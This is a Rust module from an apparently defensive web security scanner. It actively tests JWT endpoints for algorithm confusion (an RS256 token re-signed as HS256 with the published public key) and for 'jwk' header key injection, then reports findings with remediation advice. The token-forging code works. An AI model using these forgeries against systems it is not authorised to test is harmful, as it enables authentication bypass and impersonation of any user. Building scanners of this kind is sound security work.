//! More JWT attacks (WP-55): algorithm confusion (an RS256 token forged as HS256, signed with the public key) and a
//! `jwk` header that carries the key the token is verified with. Both reuse the token the request already carries,
//! keep its claims as they are, and report only when the forged token gets the same answer as the original after
//! the control (a changed signature) was refused. A `jku` header (a key set fetched from a URL of the attacker's
//! choosing) cannot be proved in band; `active-jwt-jku-oast` (in `oast.rs`) sends it through the out-of-band channel.

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD as B64};
use hmac::{Hmac, KeyInit, Mac};
use serde_json::{Value, json};
use sha2::Sha256;

use crate::checks::Hit;
use crate::extra::{JWT, replace, report_at};
use crate::{Answer, Confidence, Req, Severity, Shared, Strength, Target};

/// Where key sets are usually published, tried in this order.
const JWKS_PATHS: &[&str] = &[
    "/.well-known/jwks.json",
    "/jwks.json",
    "/.well-known/openid-configuration/jwks",
];

fn sign(key: &[u8], input: &str) -> String {
    // HMAC takes a key of any length.
    let mut m = <Hmac<Sha256> as KeyInit>::new_from_slice(key).expect("any key length");
    m.update(input.as_bytes());
    B64.encode(m.finalize().into_bytes())
}

fn der(tag: u8, body: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    match body.len() {
        n if n < 0x80 => out.push(n as u8),
        n if n <= 0xff => out.extend([0x81, n as u8]),
        n => out.extend([0x82, (n >> 8) as u8, n as u8]),
    }
    out.extend_from_slice(body);
    out
}

fn der_uint(b: &[u8]) -> Vec<u8> {
    let b = match b.iter().position(|x| *x != 0) {
        Some(i) => &b[i..],
        None => &[0],
    };
    let mut v = Vec::with_capacity(b.len() + 1);
    if b[0] & 0x80 != 0 {
        v.push(0);
    }
    v.extend_from_slice(b);
    der(0x02, &v)
}

fn pem(label: &str, der: &[u8], trailing_newline: bool) -> String {
    let b64 = STANDARD.encode(der);
    let mut out = format!("-----BEGIN {label}-----\n");
    for chunk in b64.as_bytes().chunks(64) {
        out.push_str(&String::from_utf8_lossy(chunk));
        out.push('\n');
    }
    out.push_str(&format!("-----END {label}-----"));
    if trailing_newline {
        out.push('\n');
    }
    out
}

/// The ways a public RSA key is written as text (what a server that confuses algorithms reads from a file), most
/// common first: X.509 `SubjectPublicKeyInfo` with and without the final newline, and PKCS#1.
pub(crate) fn rsa_pems(n: &[u8], e: &[u8]) -> Vec<String> {
    let pkcs1 = der(0x30, &[der_uint(n), der_uint(e)].concat());
    // rsaEncryption (1.2.840.113549.1.1.1) with NULL parameters.
    let alg = der(
        0x30,
        &[
            der(0x06, &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x01]),
            vec![0x05, 0x00],
        ]
        .concat(),
    );
    let spki = der(0x30, &[alg, der(0x03, &[&[0u8][..], &pkcs1].concat())].concat());
    vec![
        pem("PUBLIC KEY", &spki, true),
        pem("PUBLIC KEY", &spki, false),
        pem("RSA PUBLIC KEY", &pkcs1, true),
    ]
}

/// `scheme://authority` of a request.
fn origin(req: &Req) -> String {
    let u = req.base_url();
    let rest = u.split_once("://").map_or(u.as_str(), |(_, r)| r);
    let host_end = rest.find('/').unwrap_or(rest.len());
    let scheme_len = u.len() - rest.len();
    u[..scheme_len + host_end].to_string()
}

/// The RSA key published for `kid` (or the first RSA key when the token names none): modulus and exponent.
async fn published_key(sh: &Shared, req: &Req, kid: Option<&str>) -> Option<(Vec<u8>, Vec<u8>)> {
    let paths = if sh.opts.strength == Strength::Low {
        &JWKS_PATHS[..1]
    } else {
        JWKS_PATHS
    };
    for path in paths {
        let t = Target {
            method: None,
            url: format!("{}{path}", origin(req)),
            headers: vec![],
            body: None,
            content_type: None,
            fields: Default::default(),
        };
        let Ok(r) = Req::from_target(&t, &sh.opts.headers) else {
            continue;
        };
        let a = sh.send(&r, r.bytes(None)).await?;
        if a.status != 200 {
            continue;
        }
        let Ok(v) = serde_json::from_str::<Value>(&a.body) else {
            continue;
        };
        let keys = v["keys"].as_array()?;
        let mut rsa = keys.iter().filter(|k| k["kty"] == "RSA");
        let key = match kid {
            Some(kid) => rsa.find(|k| k["kid"] == kid),
            None => rsa.next(),
        };
        if let Some(k) = key
            && let (Some(n), Some(e)) = (
                k["n"]
                    .as_str()
                    .and_then(|n| B64.decode(n.trim_end_matches('=')).ok()),
                k["e"]
                    .as_str()
                    .and_then(|e| B64.decode(e.trim_end_matches('=')).ok()),
            )
            && !n.is_empty()
            && !e.is_empty()
        {
            return Some((n, e));
        }
    }
    None
}

/// Both attacks on one token. `base` is the answer to the request as it was sent, a success; the caller has seen
/// that a token with a changed signature is refused.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn attack(
    sh: &Shared,
    req: &Req,
    raw: &[u8],
    tok: &str,
    payload: &str,
    head: &Value,
    base: &Answer,
) -> Option<()> {
    let same = |a: &Answer| a.status == base.status;
    let alg = head["alg"].as_str().unwrap_or("");

    // Algorithm confusion: the server verifies "HS256" with the key it keeps for RS256, the public key.
    if alg.starts_with("RS") || alg.starts_with("PS") {
        let kid = head["kid"].as_str();
        if let Some((n, e)) = published_key(sh, req, kid).await {
            let mut h = json!({"alg": "HS256", "typ": "JWT"});
            if let Some(k) = kid {
                h["kid"] = json!(k);
            }
            let h = B64.encode(h.to_string());
            let input = format!("{h}.{payload}");
            let pems = rsa_pems(&n, &e);
            let take = if sh.opts.strength == Strength::Low {
                1
            } else {
                pems.len()
            };
            for key in &pems[..take] {
                let forged = format!("{input}.{}", sign(key.as_bytes(), &input));
                let a = sh.send(req, replace(raw, tok, &forged)).await?;
                if same(&a) {
                    report_at(
                        sh,
                        req,
                        "jwt:key-confusion".into(),
                        a.flow_id,
                        Hit {
                            check: JWT,
                            title: "JWT algorithm confusion (RS256 accepted as HS256)",
                            severity: Severity::High,
                            confidence: Confidence::Firm,
                            payload: forged,
                            detail: format!(
                                "The token was signed with {alg}, and the key set the server publishes holds its \
                                 public key. The same claims signed as HS256 with that public key as the secret \
                                 got the same answer (status {}) as the original, while a changed signature was \
                                 refused: anyone can sign tokens for any user.",
                                a.status
                            ),
                            remediation: "Fix the algorithm the server accepts (RS256 only) when verifying, and do \
                                          not let the `alg` header choose how the key is used.",
                            cwe: 347,
                        },
                    );
                    break;
                }
            }
        }
    }

    // `jwk` injection: HS256 with a key of our own in the header, which the server uses to verify the signature.
    let secret = format!("{}key", sh.marker());
    let h = B64.encode(
        json!({"alg": "HS256", "typ": "JWT", "jwk": {"kty": "oct", "k": B64.encode(&secret)}}).to_string(),
    );
    let input = format!("{h}.{payload}");
    let forged = format!("{input}.{}", sign(secret.as_bytes(), &input));
    let a = sh.send(req, replace(raw, tok, &forged)).await?;
    if same(&a) {
        report_at(
            sh,
            req,
            "jwt:jwk-injection".into(),
            a.flow_id,
            Hit {
                check: JWT,
                title: "JWT verified with a key from its own header",
                severity: Severity::High,
                confidence: Confidence::Firm,
                payload: forged,
                detail: format!(
                    "A token carrying its own key in the `jwk` header and signed with that key got the same \
                     answer (status {}) as the original, while a changed signature was refused: the server trusts \
                     keys the token brings, so anyone can sign tokens for any user.",
                    a.status
                ),
                remediation: "Ignore the `jwk`, `jku` and `x5u` headers; verify only with keys the server was \
                              configured with.",
                cwe: 347,
            },
        );
    }
    Some(())
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    #[test]
    fn rsa_public_key_is_written_as_openssl_writes_it() {
        let n = B64.decode(bosun_testbed::RSA_N).unwrap();
        let pems = rsa_pems(&n, &[1, 0, 1]);
        assert_eq!(pems[0], bosun_testbed::RSA_PUBLIC_PEM);
        assert_eq!(format!("{}\n", pems[1]), pems[0]);
        assert!(pems[2].starts_with("-----BEGIN RSA PUBLIC KEY-----\n"));
    }

    #[test]
    fn short_lengths_use_the_short_form() {
        assert_eq!(der(0x04, &[1, 2]), [0x04, 2, 1, 2]);
        assert_eq!(der(0x04, &[0; 200])[..3], [0x04, 0x81, 200]);
        assert_eq!(der(0x04, &[0; 300])[..4], [0x04, 0x82, 1, 44]);
        assert_eq!(der_uint(&[0, 0x80]), [0x02, 2, 0, 0x80]);
    }
}
